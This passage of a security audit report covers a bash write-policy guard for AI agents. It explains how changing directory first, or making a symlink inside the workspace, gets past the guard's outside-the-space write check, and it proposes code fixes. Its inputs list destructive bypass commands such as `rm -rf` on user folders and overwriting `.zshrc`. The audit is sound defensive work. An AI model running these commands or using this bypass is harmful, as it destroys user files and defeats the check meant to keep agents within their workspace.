**Fix.** Move write detection to an allowlist: in space mode, commands not known to be read-only or known writers with modeled destinations are refused or sent for approval; at minimum add destination extractors for the common writers and for destination flags, and treat interpreter `-c`/`-e` code as opaque.

Sketch for `packages/policy/src/rules.ts`:

```ts
const DEST_FLAGS: Record<string, RegExp> = {
  cp: /^(-t|--target-directory=?)/,
  mv: /^(-t|--target-directory=?)/,
  ln: /^(-t|--target-directory=?)/,
  install: /^(-t|--target-directory=?)/,
  curl: /^(-o|--output=?)$/,
  wget: /^(-O|--output-document=?)$/,
  sort: /^(-o|--output=?)$/,
  tar: /^(-C|--directory=?)$/,
  unzip: /^-d$/,
};
const INTERPRETERS = /^(python3?|node|perl|ruby|osascript|php)$/;
// in checkBash, before the targets loop:
if (name && INTERPRETERS.test(name) && cmd.args.some((a) => a === '-c' || a === '-e' || a === '-pi'))
  return deny('obfuscation', 'Inline interpreter code can’t be checked.');
if (name === 'dd') targets.push(...cmd.args.filter((a) => a?.startsWith('of=')).map((a) => a!.slice(3)));
if (name === 'install' || name === 'rsync') targets.push(...WRITE_COMMANDS.cp!(cmd.args as string[]));
if (name === 'find' && cmd.args.some((a) => a === '-delete' || a === '-exec' || a === '-execdir'))
  targets.push(...(cmd.args.filter((a) => a && !a.startsWith('-')).slice(0, 1) as string[]));
const flag = name ? DEST_FLAGS[name] : undefined;
if (flag)
  cmd.args.forEach((a, i) => {
    if (a && flag.test(a)) targets.push(a.includes('=') ? a.split('=')[1] : cmd.args[i + 1]);
  });
```

## Relative write targets are resolved against the space root even after `cd`, and symlinks made in the space are not followed

- **Fingerprint:** `policy/rules/write-path-lexical-no-cwd-symlink`
- **Severity:** medium (likelihood low, impact medium)
- **Confidence:** high. Reproduced with a paired deny control; cd and symlink resolution semantics are standard.

writableTarget resolves every relative target against ctx.spaceRoot and checks containment lexically. `cd /Users/me && rm -rf proj` is allowed (the target looks like /w/space/proj) while `rm -rf /Users/me/proj` is denied; `cd /h/strukt && rm strukt.db` deletes Strukt state. A symlink the agent creates inside the space (`ln -s /Users/me link`, allowed because the link itself is inside) makes `echo x > link/.zshrc` write /Users/me/.zshrc.

**Root cause.** checkBash keeps no working-directory state across commands (cd, pushd, subshell cd) and writableTarget uses path.resolve/path.relative without realpath, so the checked path differs from the path the shell and kernel will use.

**Intended behavior.** Plan s-policy refuses writes outside the space; the decision must be about the file that will actually be written.

**Trace**

| Step        | Location                           | Scope          | What happens                                                                                                                                  |
| ----------- | ---------------------------------- | -------------- | --------------------------------------------------------------------------------------------------------------------------------------------- |
| entrypoint  | `packages/policy/src/rules.ts:193` | checkBash      | Library entry that decides whether an AI agent may run a bash script; the planned PreToolUse hook (D7.2) will call it with agent-chosen text. |
| propagation | `packages/policy/src/rules.ts:203` | checkBash      | Each command is checked independently; `cd` changes nothing in the policy state.                                                              |
| propagation | `packages/policy/src/rules.ts:57`  | writableTarget | path.resolve(ctx.spaceRoot, p) for every relative target regardless of earlier cd.                                                            |
| sink        | `packages/policy/src/rules.ts:52`  | inside         | Lexical path.relative containment; a symlink component inside the space is not resolved.                                                      |

**Evidence**

- `packages/policy/src/rules.ts:57`: Resolution base is always spaceRoot.
- `packages/policy/src/rules.ts:51`: inside() is purely lexical.
- `docs/plan/strukt-build-plan.html:558`: Refused: writes outside the space.

**Conditions**

- authorization_role: The script is chosen by an AI agent running in a space (lower trust than the user, possibly steered by prompt injection from repo or ticket content).
- system_configuration: The guard is not yet wired into an agent hook (plan D7.2); today the effect is a wrong allow decision from the library contract that the hook will rely on.

**Principal.** An agent deletes or overwrites files outside the space by changing directory first or through a symlink it creates.

**Inputs (dummy data only)**

- `cd /Users/me && rm -rf proj`
- `cd ~ && echo x > .zshrc`
- `cd /h/strukt && rm strukt.db`
- `ln -s /Users/me link && echo x > link/.zshrc`
- `ln -s /h/strukt s && rm -rf s/strukt.db`
- `rm -rf /Users/me/proj`

**Reproduction**

1. Run agents/v-policy-fs/artifacts/harness.mts with the target's tsx loader inside the audit sandbox; it calls await initBash() and then checkBash(script, ctx) with ctx { mode: 'space', spaceRoot: '/w/space', branch: 'feat-x', struktHome: '/h/strukt', checksPassed: true, home: '/Users/me' } (mode varied where stated). Nothing is executed as bash.
2. See group c3_cwd_symlink against the control `rm -rf /Users/me/proj`.
3. Recorded output: agents/v-policy-fs/artifacts/results.json.

**Observed result.** All five cd/symlink payloads -> allow; control -> deny (writes-outside).

**Impact.** Deletion or overwrite of user files and Strukt state outside the worktree with ordinary commands, limited to what the user uid can write.

**Likelihood.** Not reachable by a live agent until the D7.2 hook lands; once wired, the bypass is a one-line command any agent could produce, including unintentionally.

**Fix.** Track cwd across the command list (deny or mark opaque when cd/pushd has a target outside the space or a runtime-built one), and at decision time resolve the deepest existing ancestor of each target with fs.realpathSync before the containment check; deny creating symlinks whose target is outside the space.

Sketch for `packages/policy/src/rules.ts`:

```ts
import { realpathSync } from 'node:fs';
function real(p: string): string {
  let cur = p;
  const tail: string[] = [];
  for (;;) {
    try {
      return path.join(realpathSync(cur), ...tail.reverse());
    } catch {
      tail.push(path.basename(cur));
      const up = path.dirname(cur);
      if (up === cur) return p;
      cur = up;
    }
  }
}
// in checkBash, before the loop: let cwd = ctx.spaceRoot;
//   if (name === 'cd' || name === 'pushd') { const t = cmd.args[0]; if (t === undefined) return deny('obfuscation', 'A path built at runtime can’t be checked.'); cwd = path.resolve(cwd, expandHome(t, ctx)); continue; }
// in writableTarget(p, ctx, cwd): const target = real(path.resolve(cwd, expandHome(p, ctx)));
// and for ln -s: deny when the link target resolves outside the space.
```
